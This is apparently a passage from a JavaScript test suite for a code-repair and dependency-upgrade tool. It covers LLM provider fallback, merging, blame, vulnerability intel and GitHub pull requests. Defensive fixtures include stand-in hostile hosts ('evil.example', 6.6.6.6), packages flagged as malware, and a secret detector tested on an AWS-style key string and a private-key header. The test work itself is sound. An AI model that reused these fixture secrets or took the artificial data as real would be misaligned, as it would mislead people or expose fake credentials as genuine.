import { parse, live, prompt, ideas, PROVIDERS } from "../server/ideas.js";
import { rivals } from "../server/rivals.js";
import { merge3, plan, build, choices } from "../public/engine/merge.js";
import { blame } from "../public/engine/blame.js";
import { mutants, suspects } from "../public/engine/mutate.js";
import { lines } from "../public/engine/diff.js";
import { parse as cli } from "../plugin/server/cli.mjs";
import {
  kind as licenseKind,
  coord,
  changes as licenseChanges,
  summary as licenseSummary,
} from "../plugin/server/licenses.mjs";
import { failed as ciFailed, runOf, named, sketch, linked } from "../plugin/server/ci.mjs";
import { rate, lines as guardLines } from "../plugin/server/guard.mjs";
import { asked } from "../plugin/server/audit.mjs";
import {
  signed,
  npmLock,
  npmManifest,
  pipReqs,
  changed,
  packagesComment,
} from "../server/pulls.js";
import { createHmac } from "node:crypto";
import assert from "node:assert/strict";
const F = { "a.py": "def f(x):\n    return x + 1\n" },
  P = (e) => JSON.stringify({ proposals: e }),
  ed = (find, replace, file = "a.py") => ({
    title: "t",
    why: "w",
    edits: [{ file, find, replace }],
  });
assert.equal(
  parse("```json\n" + P([ed("x + 1", "x + 2")]) + "\n```", F, 4).proposals[0].files["a.py"],
  "def f(x):\n    return x + 2\n",
);
assert.equal(
  parse(P([ed("x + 1", "$& $1")]), F, 4).proposals[0].files["a.py"].includes("$& $1"),
  true,
);
const r = parse(
  P([
    ed("nope", "a"),
    ed("x", "y"),
    ed("x + 1", "x + 1"),
    ed("x + 1", "1", "test_a.py"),
    ed("x + 1", "1", "__proto__"),
    ed("x + 1", "x"),
    ed("x + 1", "x"),
  ]),
  F,
  4,
);
assert.deepEqual([r.proposals.length, r.rejected], [1, 6]);
assert.throws(() => parse("sorry", F, 2));
const t = [
  { name: "a", ok: false, err: "E", lines: { "a.py": [1, 2] } },
  { name: "b", ok: true, lines: { "a.py": [1] } },
];
assert.equal(suspects(t)[0].line, 2);
const m = [...mutants({ "a.py": "def f(x):\n    return x + 1 # x < 1\n" }, t)];
assert(m.length > 2 && m.every((x) => x.files["a.py"].includes("# x < 1")));
assert.deepEqual(
  lines("a\nb\nc", "a\nx\nc").map((x) => x.op + x.text),
  ["-b", "+x"],
);
const q = { n: 2, files: F, test: { "t.py": "" }, tests: t, tried: [], suspects: [] };
assert(prompt(q).includes("1 of 2"));
const calls = [],
  fake = async (u, o) => {
    calls.push([u, JSON.parse(o.body).model]);
    return calls.length === 1
      ? new Response("", { status: 429 })
      : Response.json({
          choices: [{ message: { content: P([ed("x + 1", "x")]) } }],
          usage: { total_tokens: 5 },
        });
  };
const a = await ideas({ GEMINI_API_KEY: "x", GROQ_API_KEY: "y" }, q, fake);
assert.equal(a.provider, "groq");
assert.equal(calls.length, 2);
// fallback order; the paid one is skipped once the budget is spent and its cost is counted
assert.deepEqual(
  PROVIDERS.map((p) => p.id),
  ["mistral", "gemini", "cerebras", "openrouter", "nvidia", "groq"],
);
const keys = Object.fromEntries(PROVIDERS.map((p) => [p.key, "k"])),
  hosts = [],
  down = async (u, o) => {
    hosts.push(new URL(u).hostname);
    const b = JSON.parse(o.body);
    if (u.includes("openrouter")) {
      assert.deepEqual(b.usage, { include: true });
      return Response.json({
        choices: [{ message: { content: P([ed("x + 1", "x")]) } }],
        usage: { total_tokens: 9, cost: 0.004 },
      });
    }
    assert.equal(b.usage, undefined);
    return new Response("", { status: 400 });
  };
let spent = 0;
const viaOR = await ideas(keys, q, down, { left: () => true, add: (x) => (spent += x) });
assert.equal(viaOR.provider, "openrouter");
assert.equal(viaOR.usd, 0.004);
assert.equal(spent, 0.004);
assert.deepEqual(hosts, [
  "api.mistral.ai",
  "generativelanguage.googleapis.com",
  "api.cerebras.ai",
  "openrouter.ai",
]);
hosts.length = 0;
await assert.rejects(
  ideas(keys, q, down, { left: () => false, add: () => {} }),
  (e) => e.status === 502 && e.message.includes("openrouter: daily budget reached"),
);
assert(!hosts.includes("openrouter.ai") && hosts.at(-1) === "api.groq.com");
// rivals use the same chain; an answer without calls is not usable
let tries = 0;
const rv = await rivals(
  { CEREBRAS_API_KEY: "k", GROQ_API_KEY: "k" },
  { task: "add one to x", code: "def f(x):\n    return x + 1\n" },
  async () => {
    tries++;
    const r = [{ approach: "a", code: "def f(x):\n    return x + 1\n" }];
    return Response.json({
      choices: [
        {
          message: {
            content: JSON.stringify({ rivals: r, calls: tries < 3 ? [] : ["f(1)"] }),
          },
        },
      ],
    });
  },
);
assert.equal(rv.provider, "groq");
assert.equal(rv.calls[0], "f(1)");
await assert.rejects(ideas({}, q), (e) => e.status === 503);
assert(
  prompt({
    n: 2,
    files: { "a.py": "x", "d.csv": "y".repeat(5000) },
    main: "a.py",
    crash: { err: "E1", locals: { z: "1" }, samples: [] },
  }).length < 2000,
);
let sent;
const cf = async (u, o) => {
  sent = JSON.parse(o.body);
  return Response.json({
    type: "message",
    role: "assistant",
    model: "claude-opus-5-5",
    stop_reason: "end_turn",
    content: [
      { type: "thinking", thinking: "" },
      { type: "text", text: P([ed("x + 1", "x")]) },
    ],
    usage: { input_tokens: 1000, output_tokens: 1000 },
  });
};
let paid = 0;
const b = await ideas({ ANTHROPIC_API_KEY: "x" }, q, cf, {
  left: () => true,
  add: (x) => (paid += x),
});
assert.equal(b.provider, "claude");
assert.equal(paid, 0.024);
assert.equal(sent.output_config.format.type, "json_schema");
assert.equal(sent.fallbacks, "default");
await assert.rejects(
  ideas({ ANTHROPIC_API_KEY: "x" }, q, cf, { left: () => false, add() {} }),
  /budget/,
);

// ---- proposals arrive while the model is still writing
{
  const two = P([ed("x + 1", "x"), ed("x + 1", "x - 1"), ed("not there", "y")]),
    whole = parse(two, q.files, 8).proposals;
  for (const size of [1, 7, 10000]) {
    const got = [],
      feed = live({ files: q.files, n: 8 }, (p) => got.push(p));
    feed(null);
    feed('{"proposals":[{"title":"cut of');
    feed(null); // the model started over
    for (let i = 0; i < two.length; i += size) feed(two.slice(i, i + size));
    assert.deepEqual(got, whole);
  }
  const events = [
      {
        type: "message_start",
        message: {
          type: "message",
          role: "assistant",
          model: "claude-opus-5-5",
          content: [],
          stop_reason: null,
          usage: { input_tokens: 1000, output_tokens: 1 },
        },
      },
      { type: "content_block_start", index: 0, content_block: { type: "text", text: "" } },
      ...two.match(/[^]{1,9}/g).map((text) => ({
        type: "content_block_delta",
        index: 0,
        delta: { type: "text_delta", text },
      })),
      { type: "content_block_stop", index: 0 },
      { type: "message_delta", delta: { stop_reason: "end_turn" }, usage: { output_tokens: 1000 } },
      { type: "message_stop" },
    ],
    sse = async () =>
      new Response(events.map((e) => `event: ${e.type}\ndata: ${JSON.stringify(e)}\n\n`).join(""), {
        headers: { "content-type": "text/event-stream" },
      }),
    got = [];
  let cost = 0;
  const r = await ideas(
    { ANTHROPIC_API_KEY: "x" },
    q,
    sse,
    { left: () => true, add: (x) => (cost += x) },
    (p) => got.push(p),
  );
  assert.deepEqual(got, r.proposals);
  assert.equal(cost, 0.024);
}
// ---- who broke it: every length, every culprit, every width
for (let n = 2; n < 20; n++)
  for (let culprit = 1; culprit < n; culprit++)
    for (const width of [1, 2, 4]) {
      const r = await blame([...Array(n).keys()], async (i) => i < culprit, width);
      assert.deepEqual([r.good, r.bad, r.between], [culprit - 1, culprit, []]);
      if (width === 1) assert(r.tested <= 3 + Math.ceil(Math.log2(n)));
    }
{
  const run = (s, w = 2) => blame([...s], async (c) => ({ o: true, x: false, "?": null })[c], w);
  assert.deepEqual((await run("oo??xx")).between, ["?", "?"]);
  assert.equal((await run("xxoxx")).good, "o");
  assert.match((await run("ooo")).reason, /passes now/);
  assert.match((await run("xxx")).reason, /every earlier/);
  assert.match((await run("x")).reason, /no earlier/);
}
// ---- joining two versions
{
  const flat = (parts) =>
      parts
        .flatMap((p) => (Array.isArray(p) ? p : [["<", ...p.a, "|", ...p.b, ">"].join(" ")]))
        .join("\n"),
    m = (o, a, b) => flat(merge3(o, a, b));
  assert.equal(m("1\n2\n3\n4\n5", "1\nA\n3\n4\n5", "1\n2\n3\n4\nB"), "1\nA\n3\n4\nB");
  assert.equal(m("1\n2\n3", "1\nX\n3", "1\nX\n3"), "1\nX\n3");
  assert.equal(m("1\n2\n3", "1\nX\n3", "1\nY\n3"), "1\n< X | Y >\n3");
  assert.equal(m("1\n", "1\na\n", "1\nb\n"), "1\n< a | b >\n");
  assert.equal(m("", "a", "b"), "< a | b >");
  const near = merge3("1\n2", "A\n2", "1\nnew\n2").find((p) => p.a);
  assert.deepEqual(near.each, ["A", "new"]);
  assert.equal(merge3("1\n", "1\na\n", "1\nb\n").find((p) => p.a).each, undefined);
  assert.equal(merge3("1\n2", "1\nX", "Y\nZ").find((p) => p.a).each, undefined);
  // random edits: joining with an unchanged side gives the other side, and the sides are interchangeable
  let seed = 7;
  const rnd = (n) => (seed = (seed * 48271) % 2147483647) % n,
    edit = (s) => {
      const l = s.split("\n");
      for (let k = rnd(4); k >= 0; k--) {
        const i = rnd(l.length + 1);
        if (rnd(3) === 0) l.splice(i, 1 + rnd(3));
        else if (rnd(2)) l.splice(i, 0, "n" + rnd(9));
        else if (i < l.length) l[i] = "e" + rnd(9);
      }
      return l.join("\n");
    };
  for (let k = 0; k < 3000; k++) {
    const o = Array.from({ length: rnd(12) }, () => "l" + rnd(6)).join("\n"),
      a = edit(o),
      b = edit(o),
      P = merge3(o, a, b),
      pick = (s) => P.flatMap((p) => (Array.isArray(p) ? p : p[s])).join("\n");
    assert.equal(flat(merge3(o, a, o)), a);
    assert.equal(flat(merge3(o, o, b)), b);
    assert.equal(flat(merge3(o, a, a)), a);
    const Q = merge3(o, b, a)
      .flatMap((p) => (Array.isArray(p) ? p : p.b))
      .join("\n");
    assert.equal(pick("a"), Q);
  }
  const W = {
      base: { x: "1\n2", gone: "g", same: "s", bin: null },
      a: { x: "1\n2\na", gone: "G", same: "s", bin: null },
      b: { x: "1\n2\nb", same: "s", bin: null, fresh: "f" },
    },
    hash = { base: "0", a: "1", b: "2" },
    J = plan(
      ["bin", "fresh", "gone", "same", "x"],
      (s, f) => (f in W[s] ? (W[s][f] ?? hash[s]) : undefined),
      (s, f) => W[s][f],
    );
  assert.deepEqual(J.take, ["fresh"]);
  assert.deepEqual(
    J.clashes.map((c) => c.file),
    ["bin", "gone", "x"],
  );
  const all = choices(J.clashes).map((w) => build(J, w));
  assert.equal(all.length, 8);
  assert.deepEqual(all[0], { files: { x: "1\n2\na\nb" }, take: ["fresh"] });
  assert.deepEqual(all[3], { files: { x: "1\n2\nb" }, take: ["fresh", "bin", "gone"] });
}
{
  const { order, usable, climb, join, digest } = await import("../plugin/server/advisories.mjs"),
    { together } = await import("../plugin/server/upgrade.mjs"),
    { readLock, readPip, editManifest, editRequirements } =
      await import("../plugin/server/packages.mjs");
  const sorted = [
    "1.0.0-rc.2",
    "1.0.0-rc.10",
    "1.0.0",
    "1.0.0.post1",
    "1.2",
    "1.10.0",
    "2.0b1",
    "2.0",
  ];
  assert.deepEqual([...sorted].reverse().sort(order), sorted);
  const day = 864e5,
    v = (version, age, old = false) => ({ version, at: 100 * day - age * day, old }),
    names = (l) => l.map((x) => x.version);
  // no preview, deprecated or days old release, unless nothing else is left
  assert.deepEqual(
    names(
      usable(
        [v("1.0", 90), v("1.1", 50), v("1.2", 40, true), v("2.0-rc.1", 30), v("2.0", 1)],
        "1.0",
        100 * day,
      ),
    ),
    ["1.1"],
  );
  assert.deepEqual(names(usable([v("1.0", 90), v("1.1", 1)], "1.0", 100 * day)), ["1.1"]);
  assert.deepEqual(climb(["1.3", "1.2", "2.0", "3.1"], "1.0"), ["1.2", "2.0", "3.1"]);
  assert.deepEqual(climb(["0.3.1", "0.4.0"], "0.3.0"), ["0.3.1", "0.4.0"]);
  const a = digest({
      id: "GHSA-1",
      aliases: ["CVE-2020-1"],
      summary: "s",
      database_specific: { severity: "HIGH" },
    }),
    b = digest({ id: "PYSEC-1", aliases: ["CVE-2020-1"] }),
    c = digest({ id: "MAL-1" });
  assert.equal(digest({ id: "GHSA-2", withdrawn: "2020" }), null);
  const holes = join([b, c, a]);
  assert.equal(holes.length, 2);
  assert.ok(holes.some((h) => h.malware) && holes.some((h) => h.level === 3 && h.title === "s"));

  const npm = "https://registry.npmjs.org/x.tgz",
    lock = {
      packages: {
        "": {},
        "node_modules/a": { version: "1.0.0", resolved: npm, dependencies: { b: "1", c: "1" } },
        "node_modules/a/node_modules/b": {
          version: "1.0.0",
          resolved: npm,
          dependencies: { c: "1" },
        },
        "node_modules/b": { version: "2.0.0", resolved: npm },
        "node_modules/c": { version: "1.0.0", resolved: npm },
        "node_modules/@corp/x": { version: "1.0.0", resolved: "https://npm.corp.example/x.tgz" },
        "node_modules/local": { link: true, resolved: "local" },
      },
    },
    got = readLock(
      JSON.stringify(lock),
      JSON.stringify({ dependencies: { a: "^1", b: "^2", "@corp/x": "1" } }),
    );
  assert.equal(got.hidden, 1);
  assert.ok(!got.list.some((p) => p.name === "@corp/x"));
  assert.deepEqual(
    got.list.map((p) => [p.at, p.direct, p.via]),
    [
      ["node_modules/a", true, []],
      ["node_modules/a/node_modules/b", false, ["a"]],
      ["node_modules/b", true, []],
      ["node_modules/c", false, ["a"]],
    ],
  );
  assert.equal(
    editManifest(
      '{\r\n\t"dependencies": {\r\n\t\t"a": "~1.0",\r\n\t\t"b": "1.0",\r\n\t\t"c": "github:x/y"\r\n\t}\r\n}\r\n',
      {
        set: { a: "2.0.0", b: "2.0.0", c: "2.0.0" },
      },
    ),
    '{\r\n\t"dependencies": {\r\n\t\t"a": "~2.0.0",\r\n\t\t"b": "2.0.0",\r\n\t\t"c": "github:x/y"\r\n\t}\r\n}\r\n',
  );
  assert.deepEqual(
    editRequirements(
      {
        "requirements.txt":
          '# a\nFlask[async]>=2,<3 ; python_version > "3.8"  # web\n-r more.txt\nurllib3',
        "more.txt": "Typing_Extensions~=4.0\n",
      },
      { flask: "3.1.0", "typing-extensions": "4.9", idna: "3.7" },
    ),
    {
      "requirements.txt":
        '# a\nFlask[async]==3.1.0 ; python_version > "3.8"  # web\n-r more.txt\nurllib3\nidna==3.7\n',
      "more.txt": "Typing_Extensions==4.9\n",
    },
  );
  assert.deepEqual(
    readPip(
      [
        { name: "Requests", version: "2", needs: ["urllib3"] },
        { name: "urllib3", version: "1", needs: [] },
        { name: "mine", version: "1", needs: [], own: true },
        { name: "pip", version: "9", needs: [] },
      ],
      ["requests", "mine"],
    ).list.map((p) => [p.name, p.direct, p.via]),
    [
      ["requests", true, []],
      ["urllib3", false, ["requests"]],
    ],
  );
  assert.deepEqual(
    together([{ set: { a: "1.9" } }, { set: { a: "1.10" }, update: ["b"] }, { update: ["b"] }]),
    {
      set: { a: "1.10" },
      update: ["b"],
      override: {},
    },
  );
}
{
  const { release, allows, places, move, newer } = await import("../plugin/server/versions.mjs"),
    { loosen } = await import("../plugin/server/runtime.mjs");
  assert.equal(release("node", "v18.17.0"), "18");
  assert.equal(release("node", "lts/Hydrogen"), "18");
  assert.equal(release("node", "lts/*"), null);
  assert.equal(release("python", "3.10.4"), "3.10");
  for (const [range, v, yes] of [
    [">=18", "24.1.0", true],
    [">=18 <21", "24.1.0", false],
    [">= 18.0.0 < 25", "24.1.0", true],
    ["^18 || ^20.3", "20.4.0", true],
    ["^18 || ^20.3", "20.1.0", false],
    ["18.x", "18.9.1", true],
    ["<=20", "20.4.0", true],
    ["~=3.9", "3.13.1", true],
    [">=3.9,<3.12", "3.12.0", false],
    [">=3.9,!=3.12.*", "3.12.4", false],
    ["==3.9.*", "3.9.2", true],
    ["18 - 20", "19.0.0", null],
    ["*", "24.0.0", true],
  ])
    assert.equal(allows(range, v), yes, range + " " + v);
  const files = {
      ".nvmrc": "v18.17.0\n",
      Dockerfile:
        "FROM node:18-buster AS a\nRUN npm ci\nFROM --platform=linux/amd64 node:18.17-alpine\nFROM node:18@sha256:abc\nFROM python:3.9\n",
      ".github/workflows/ci.yml":
        "steps:\n  - uses: actions/setup-node@v4\n    with:\n      node-version: 18 # old\n  m:\n    node-version: [16, 18]\n",
      "package.json": '{\n  "engines": { "npm": ">=8", "node": "18.x" }\n}\n',
    },
    has = async (_, t) => !t.includes("buster");
  assert.deepEqual(
    places("node", files).map((p) => p.release),
    ["18", "18", "18", "18", "18", undefined, "18"],
  );
  const m = await move("node", files, "18", "24.2.0", has);
  assert.equal(m.files[".nvmrc"], "v24.2.0\n");
  assert.equal(
    m.files.Dockerfile,
    "FROM node:24 AS a\nRUN npm ci\nFROM --platform=linux/amd64 node:24.2-alpine\nFROM node:18@sha256:abc\nFROM python:3.9\n",
  );
  assert.ok(m.files[".github/workflows/ci.yml"].includes("node-version: 24 # old\n"));
  assert.ok(m.files[".github/workflows/ci.yml"].includes("[16, 18]"));
  assert.ok(m.files["package.json"].includes('"npm": ">=8", "node": "24.x"'));
  assert.equal(m.notes.length, 3);
  const p = await move(
    "python",
    {
      "w/ci.yml": "      python-version: 3.9\n",
      "pyproject.toml": '[project]\nrequires-python = ">=3.9"\n',
      "runtime.txt": "python-3.9.18",
    },
    "3.9",
    "3.10.2",
    has,
  );
  assert.deepEqual(p, {
    files: { "w/ci.yml": '      python-version: "3.10"\n', "runtime.txt": "python-3.10.2" },
    notes: [],
  });
  const all = [
    { name: "26", born: "2026-05-05", ends: "2029-04-30", lts: "2026-10-28" },
    { name: "25", born: "2025-10-15", ends: "2026-06-01", lts: null },
    { name: "24", born: "2025-05-06", ends: "2028-04-30", lts: "2025-10-28" },
    { name: "20", born: "2023-04-18", ends: "2026-04-30", lts: "2023-10-24" },
  ];
  const on = (day) => newer("node", all, "18", day).map((x) => x.name);
  assert.deepEqual(on("2026-12-22"), ["24", "26"]);
  assert.deepEqual(on("2026-04-01"), ["20", "24"]);
  assert.equal(
    loosen("a==2.5.3 # x\nb[c]==0.4.1; python_version>'3'\nd>=1\n-r x.txt"),
    "a>=2.5.3,<3\nb[c]>=0.4.1,<0.5; python_version>'3'\nd>=1\n-r x.txt",
  );
}
{
  // A failing check is repeated alone, and only after everything beside it has finished.
  const { Road, judge } = await import("../plugin/server/packages.mjs"),
    road = new Road(),
    log = [];
  let busy = 0;
  const world = (name, fails, ms) => ({
    async run() {
      busy++;
      log.push(name + busy);
      await new Promise((r) => setTimeout(r, 15));
      busy--;
      return { code: fails-- > 0 ? 1 : 0, out: name, ms };
    },
  });
  const go = (c, o) => road.share(() => judge(c, "", 9, { road, ...o }));
  const r = await Promise.all([
    go(world("a", 1)),
    go(world("b", 0)),
    go(world("c", 2)),
    go(world("d", 0)),
  ]);
  assert.deepEqual(
    r.map((x) => [x.ok, !!x.shaky]),
    [
      [true, true],
      [true, false],
      [false, false],
      [true, false],
    ],
  );
  assert.deepEqual(log, ["a1", "b2", "c3", "d4", "a1", "c1"]);
  assert.equal((await go(world("e", 2, 10000), { normal: 200 })).ok, true);
  assert.equal((await go(world("f", 2, 300), { normal: 200 })).ok, false);
}
{
  // Intel: each source is read from its own answer shape, cached, and skipped once it fails.
  const intel = await import("../plugin/server/intel.mjs");
  const calls = [];
  const res = (status, body) =>
    new Response(typeof body === "string" ? body : JSON.stringify(body), { status });
  const fake = (routes) => async (url, init) => {
    calls.push(url);
    for (const [part, answer] of routes) if (url.includes(part)) return answer(url, init);
    return res(404, {});
  };
  const env = {
    NVD_API_KEY: "n",
    VULNERS_API_KEY: "v",
    SOCKET_API_KEY: "s",
    OTX_API_KEY: "o",
    ABUSEIPDB_API_KEY: "a",
    ABUSECH_AUTH_KEY: "b",
    URLSCAN_API_KEY: "u",
    GITGUARDIAN_API_KEY: "g",
  };
  const kev = {
    vulnerabilities: [
      {
        cveID: "CVE-2021-44228",
        dateAdded: "2021-12-10",
        dueDate: "2021-12-24",
        knownRansomwareCampaignUse: "Known",
        vulnerabilityName: "Log4j",
      },
    ],
  };
  let cache = intel.memory();
  const v = await intel.vulns(env, ["CVE-2021-44228", "CVE-2020-0001", "nope"], {
    cache,
    fetch: fake([
      ["kev-data", () => res(200, kev)],
      [
        "nvd.nist.gov",
        (u) =>
          u.endsWith("44228")
            ? res(200, {
                vulnerabilities: [
                  {
                    cve: {
                      metrics: {
                        cvssMetricV31: [
                          {
                            cvssData: {
                              baseScore: 10,
                              baseSeverity: "CRITICAL",
                              vectorString: "V",
                            },
                          },
                        ],
                      },
                      weaknesses: [
                        { description: [{ value: "CWE-917" }, { value: "NVD-CWE-noinfo" }] },
                      ],
                    },
                  },
                ],
              })
            : res(503, {}),
      ],
      [
        "vulners.com",
        () =>
          res(200, {
            data: {
              documents: {
                "CVE-2021-44228": {
                  enchantments: { exploitation: { wildExploitedSources: [{ type: "cisa_kev" }] } },
                },
              },
              references: { "CVE-2021-44228": { exploitdb: [1, 2], metasploit: [3], nessus: [4] } },
            },
          }),
      ],
    ]),
  });
  assert.deepEqual(Object.keys(v.cves), ["CVE-2021-44228", "CVE-2020-0001"]);
  assert.equal(v.cves["CVE-2021-44228"].kev.ransomware, true);
  assert.deepEqual(v.cves["CVE-2021-44228"].nvd.cwe, ["CWE-917"]);
  assert.deepEqual(v.cves["CVE-2021-44228"].vulners, { exploits: 3, wild: ["cisa_kev"] });
  assert.match(v.failed.nvd, /503/);
  // the second ask is answered from the cache
  calls.length = 0;
  await intel.vulns(env, ["CVE-2021-44228"], { cache, fetch: fake([]) });
  assert.deepEqual(calls, []);

  const sock =
    JSON.stringify({
      namespace: "scope",
      name: "Bad",
      version: "1.0.0",
      score: { overall: 0, supplyChain: 0.1 },
      alerts: [
        { type: "malware", severity: "critical" },
        { type: "networkAccess", severity: "middle" },
        { type: "unpopular", severity: "low" },
      ],
    }) + "\n{garbage\n";
  const p = await intel.packages(
    env,
    "npm",
    [
      { name: "@scope/bad", version: "1.0.0" },
      { name: "good", version: "2.0.0" },
    ],
    {
      cache: intel.memory(),
      fetch: fake([
        ["api.socket.dev", () => res(200, sock)],
        [
          "packages/good/versions",
          () =>
            res(200, {
              relatedProjects: [
                { relationType: "SOURCE_REPO", projectKey: { id: "github.com/x/good" } },
              ],
              slsaProvenances: [{ verified: true }],
              publishedAt: "2026-01-01T00:00:00Z",
            }),
        ],
        [
          "projects/github.com",
          () =>
            res(200, {
              scorecard: {
                overallScore: 7.5,
                date: "d",
                checks: [
                  { name: "Fuzzing", score: 0 },
                  { name: "Maintained", score: 10 },
                  { name: "Unknown", score: -1 },
                ],
              },
            }),
        ],
      ]),
    },
  );
  assert.deepEqual(p.packages["@scope/bad@1.0.0"].socket, {
    score: 0,
    supplyChain: 0.1,
    hostile: true,
    alerts: ["malware:critical", "networkAccess:middle"],
  });
  assert.equal(p.packages["good@2.0.0"].provenance, true);
  assert.deepEqual(p.packages["good@2.0.0"].scorecard, {
    score: 7.5,
    date: "d",
    weak: ["Fuzzing"],
  });

  const h = await intel.hosts(env, ["GitHub.com.", "6.6.6.6", "evil.example", "not a host"], {
    cache: intel.memory(),
    fetch: fake([
      [
        "otx.alienvault.com",
        (u) =>
          res(
            200,
            u.includes("github")
              ? { pulse_info: { count: 40 }, validation: [{ source: "whitelist" }] }
              : { pulse_info: { count: 1 } },
          ),
      ],
      [
        "abuseipdb",
        () => res(200, { data: { abuseConfidenceScore: 90, totalReports: 9, isTor: false } }),
      ],
      [
        "threatfox",
        (u, i) =>
          res(
            200,
            JSON.parse(i.body).search_term === "evil.example"
              ? { query_status: "ok", data: [{ malware_printable: "ClearFake" }] }
              : { query_status: "no_result" },
          ),
      ],
      [
        "urlhaus",
        () => res(200, { query_status: "ok", url_count: "500", urls: [{ url_status: "online" }] }),
      ],
      ["urlscan.io", () => res(200, { results: [] })],
    ]),
  });
  assert.deepEqual(Object.keys(h.hosts), ["github.com", "6.6.6.6", "evil.example"]);
  assert.equal(h.hosts["github.com"].bad, null);
  assert.deepEqual(h.hosts["6.6.6.6"].bad, [
    "URLhaus: 1 malware URLs online",
    "AbuseIPDB: 90% abuse confidence",
  ]);
  assert.equal(h.hosts["evil.example"].bad[0], "ThreatFox: ClearFake");

  const s = await intel.secrets(env, [{ filename: "a.py", document: "k = 1\n" }], {
    fetch: fake([
      [
        "gitguardian",
        () =>
          res(200, [
            {
              policy_breaks: [
                {
                  type: "AWS Keys",
                  validity: "valid",
                  matches: [{ line_start: 4, match: "AKIA" }, { line_start: 2 }],
                },
              ],
            },
          ]),
      ],
    ]),
  });
  assert.deepEqual(s.found, [{ file: "a.py", kind: "AWS Keys", line: 2, valid: true }]);
  assert.equal(JSON.stringify(s).includes("AKIA"), false);
  assert.equal((await intel.secrets({}, [{ filename: "a", document: "b" }])).found, null);
}
{
  // Upgrade asks the lookout: Socket stops hostile code, KEV and exploits order the holes.
  const { hostile, exploited, origins } = await import("../plugin/server/upgrade.mjs");
  const asked = [];
  const L = {
    async ask(kind, b) {
      asked.push(b);
      return {
        packages: {
          "evil@1.0.0": {
            socket: { hostile: true, alerts: ["malware:critical", "criticalCVE:critical"] },
          },
        },
        sources: ["socket"],
      };
    },
    async vulns(ids) {
      return {
        cves: {
          "CVE-1": { kev: { ransomware: true }, nvd: { score: 9.8 }, vulners: { exploits: 3 } },
        },
        sources: ["cisa-kev", "nvd"],
      };
    },
    async packages() {
      return {
        packages: {
          "a@2.0.0": {
            repo: "github.com/x/a",
            provenance: true,
            scorecard: { score: 8, weak: [] },
            virustotal: [{ file: "a.tgz", malicious: 0, engines: 70 }],
          },
          "b@1.0.0": {
            socket: { hostile: false, alerts: ["installScripts:high", "cve:high"] },
            virustotal: [{ file: "b.tgz", malicious: 5, engines: 70 }],
          },
        },
        sources: ["deps.dev"],
      };
    },
  };
  const stop = await hostile(
    L,
    "npm",
    [
      ["x", "1"],
      ["evil", "1.0.0"],
    ],
    ["evil"],
  );
  assert.match(stop, /^STOPPED/);
  assert.match(stop, /evil@1.0.0: malware:critical\n/);
  assert.deepEqual(asked[0].packages[0], { name: "evil", version: "1.0.0" });
  assert.equal(
    await hostile(
      {
        ask: async () => {
          throw Error("down");
        },
      },
      "npm",
      [["x", "1"]],
    ),
    null,
  );
  const holes = [{ cves: ["CVE-1"] }, { cves: [] }];
  assert.deepEqual(await exploited(L, holes), ["cisa-kev", "nvd"]);
  assert.deepEqual(holes[0], {
    cves: ["CVE-1"],
    kev: true,
    ransomware: true,
    exploits: 3,
    cvss: 9.8,
  });
  assert.deepEqual(holes[1].kev, false);
  const o = await origins(L, "npm", [{ name: "a", version: "2.0.0" }]);
  assert.deepEqual(o.alarm, ["b@1.0.0: 5 of 70 antivirus engines flag b.tgz"]);
  assert.match(
    o.lines[0],
    /signed build provenance from github.com\/x\/a; OpenSSF Scorecard 8\/10; files clean on VirusTotal \(70 engines\)/,
  );
  assert.match(o.lines[1], /Socket.dev: installScripts:high$/);
}
{
  // Hosts reached while installing: registries are expected, the rest is looked up.
  const { wires } = await import("../plugin/server/upgrade.mjs");
  let asked;
  const L = {
    async ask(kind, b) {
      asked = b.hosts;
      return {
        hosts: { "evil.example": { bad: ["ThreatFox: ClearFake"] }, "6.6.6.6": { bad: null } },
        sources: ["threatfox"],
      };
    },
  };
  const n1 = {
      hosts: [
        { ip: "104.16.4.34", name: "registry.npmjs.org", ports: ["tcp/443"] },
        { ip: "1.2.3.4", name: "evil.example", ports: ["tcp/443"] },
      ],
    },
    n2 = {
      hosts: [
        { ip: "6.6.6.6", name: null, ports: ["tcp/8080"] },
        { ip: "1.2.3.4", name: "evil.example", ports: ["tcp/80"] },
      ],
    };
  const w = await wires(L, "npm", [n1, n2]);
  assert.deepEqual(asked, ["evil.example", "6.6.6.6"]);
  assert.equal(
    w.line,
    "While installing, the packages also reached: evil.example (tcp/443, tcp/80), 6.6.6.6 (tcp/8080) (checked with threatfox).",
  );
  assert.deepEqual(w.alarm, [
    "installing reached evil.example, known as hostile: ThreatFox: ClearFake",
  ]);
  assert.equal(
    (await wires(L, "npm", [n1.hosts.slice(0, 1) && { hosts: n1.hosts.slice(0, 1) }])).line,
    "While installing, the packages reached only their registries.",
  );
  assert.deepEqual(await wires(L, "pip", [null, null]), { line: "", alarm: [] });
}
{
  // Pull requests: key shapes, remotes, and the order of GitHub calls.
  const { shapes, repoOf, GitHub } = await import("../plugin/server/github.mjs");
  assert.deepEqual(
    shapes([
      {
        filename: "a.py",
        document: 'x = 1\nk = "AKIA' + 'QX7RZ2M4KD9WPL3T"\n-----BEGIN OPENSSH PRIVATE KEY-----',
      },
    ]),
    [
      { file: "a.py", kind: "AWS access key", line: 2 },
      { file: "a.py", kind: "private key", line: 3 },
    ],
  );
  assert.deepEqual(shapes([{ filename: "b.py", document: "AKIA_EXAMPLE = 1  # sk-short" }]), []);
  assert.equal(repoOf("git@github.com:odgradev/odgra.git\n"), "odgradev/odgra");
  assert.equal(repoOf("https://github.com/a-b/c.d"), "a-b/c.d");
  assert.equal(repoOf("https://gitlab.com/a/b"), null);
  const log = [];
  const gh = (same) =>
    new GitHub("t", async (url, init) => {
      const p = url.replace("https://api.github.com/repos/o/r", "");
      log.push(init.method + " " + p);
      const o = {
        "": { default_branch: "main" },
        "/git/ref/heads/main": { object: { sha: "tip" } },
        "/git/commits/tip": { tree: { sha: "T0" } },
        "/git/blobs": { sha: "B" },
        "/git/trees": { sha: same ? "T0" : "T1" },
        "/git/commits": { sha: "C" },
        "/git/refs": {},
        "/pulls": { html_url: "https://github.com/o/r/pull/7", number: 7 },
      }[p];
      return new Response(JSON.stringify(o), { status: init.method === "POST" ? 201 : 200 });
    });
  const r = await gh(false).open({
    repo: "o/r",
    branch: "odgra/x",
    title: "t",
    body: "b",
    files: { "a.py": Buffer.from("1") },
  });
  assert.deepEqual(r, {
    url: "https://github.com/o/r/pull/7",
    number: 7,
    branch: "odgra/x",
    base: "main",
    commit: "C",
  });
  assert.deepEqual(log, [
    "GET ",
    "GET /git/ref/heads/main",
    "GET /git/commits/tip",
    "POST /git/blobs",
